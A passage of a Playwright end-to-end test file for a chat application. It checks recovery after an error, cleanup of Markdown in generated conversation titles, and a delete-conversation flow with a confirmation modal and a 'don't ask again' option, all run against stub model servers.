    await expect(page.getByTestId('msg-error')).toBeHidden({ timeout: 5_000 })

    await page.getByTestId('composer-input').fill('continue')
    await page.getByTestId('composer-input').press('Enter')
    await expect(page.getByTestId('msg-assistant').last())
      .toContainText('[previous: "Hello!', { timeout: 10_000 })
  } finally {
    stub.kill()
  }
})

test('a Markdown title is cleaned, and the question titles the chat first (UI-3, UI-4)', async ({ page }) => {
  const mdPort = workerPort(8796)
  const mdStub = await startStub(mdPort, { TITLE_MARKDOWN: '1', STREAM_DELAY_MS: '120' })
  try {
    await completeOnboarding(page, mdPort)
    const q = 'Compare Python and Rust typing'
    await page.getByTestId('composer-input').fill(q)
    await page.getByTestId('composer-input').press('Enter')

    // While the slow model thinks, the question itself is the title.
    await expect(page.getByTestId('conv-title')).toHaveText(q)

    // The generated title is the first line, Markdown stripped.
    await expect(page.getByTestId('conv-title')).toHaveText('Lang Typing', { timeout: 15_000 })
  } finally {
    mdStub.kill()
  }
})

test('deleting a conversation: short menu label, confirm modal, “don’t ask again”', async ({ page }) => {
  await completeOnboarding(page, PORT)

  // The only step needed for a conversation to exist in the list.
  const speak = async () => {
    await page.getByTestId('composer-input').fill('To delete')
    await page.getByTestId('composer-input').press('Enter')
    await expect(page.getByTestId('conv-title')).toHaveText('Stub Title', { timeout: 10_000 })
  }

  await speak()

  // The ⋯ menu offers a short “Delete”, not the warning paragraph.
  await page.getByTestId('conv-menu').click()
  await expect(page.getByTestId('conv-delete')).toHaveText('Delete')
  await page.getByTestId('conv-delete').click()

  // First time: the warning modal, with the opt-out checked.
  await expect(page.getByTestId('modal')).toBeVisible()
  await page.getByTestId('delete-no-ask').locator('input').check()
  await page.getByTestId('modal-confirm').click()
  await expect(page.getByTestId('conv-list').locator('.it')).toHaveCount(0)

  // Second time: the same action deletes without any modal.
  await speak()
  await expect(page.getByTestId('conv-list').locator('.it')).toHaveCount(1)
  await page.getByTestId('conv-menu').click()
  await page.getByTestId('conv-delete').click()
  await expect(page.getByTestId('modal')).toHaveCount(0)
  await expect(page.getByTestId('conv-list').locator('.it')).toHaveCount(0)
})
